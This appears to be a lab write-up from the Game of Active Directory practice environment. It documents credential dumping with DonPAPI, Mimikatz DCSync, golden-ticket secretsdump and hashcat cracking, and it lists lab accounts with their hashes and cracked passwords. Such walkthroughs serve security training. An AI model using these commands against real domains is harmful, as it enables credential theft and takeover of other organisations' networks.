# Credentials Dumping

## NORTH
### DonPAPI

```shell
donpapi collect -u robb.stark -p sexywolfy -d NORTH.local -t 10.1.0.11
```

![north-dumping-credentials-donPAPI](../../images/ad/goad/north-dumping-credentials-donPAPI.png)

Using relayed credentials:

```shell
proxychains donpapi collect --no-pass -u eddard.stark -d NORTH -t 10.1.0.22
```

![north-smb-relay-credential-dumping](../../images/ad/goad/north-smb-relay-credential-dumping.png)

By performing password spraying, the password `YouWillNotKerboroast1ngMeeeeee` belongs to `sql_svc`
### Mimikatz

With `eddard.stark` (domain admin):

```
privilege::debug
lsadump::dcsync /user:arya.stark
```

Dumping NTLM hash: `4f622f4cd4284a887228940e2ff4e709`

![north-dumping-credentials-mimikatz-cracking](../../images/ad/goad/north-dumping-credentials-mimikatz-cracking.png)

## KINGSLANDING

Dump all secrets using golden ticket from [Golden Ticket - Child domain to parent](#child-domain-to-parent):

```shell
export KRB5CCNAME=Administrator.ccache
impacket-secretsdump -k -no-pass north.sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local
```

![sevenkingdoms-secretdumps-with-golden-ticket](../../images/ad/goad/sevenkingdoms-secretdumps-with-golden-ticket.png)

Crack dumped NTLM hashes with hashcat:

```shell
hashcat -m 1000 sam_kingslanding.txt /usr/share/wordlists/rockyou.txt
```

![sevenkingdoms-sam-cracking](../../images/ad/goad/sevenkingdoms-sam-cracking.png)

Cracked the following hashes:

```
cersei.lannister:c247f62516b53893c7addcf8c349954b:il0vejaime
robert.baratheon:9029cf007326107eb1c519c84ea60dbe:iamthekingoftheworld
petyer.baelish:6c439acfa121a821552568b086c8d210:@littlefinger@
joffrey.baratheon:3b60abbc25770511334b3829866b08f1:1killerlion
```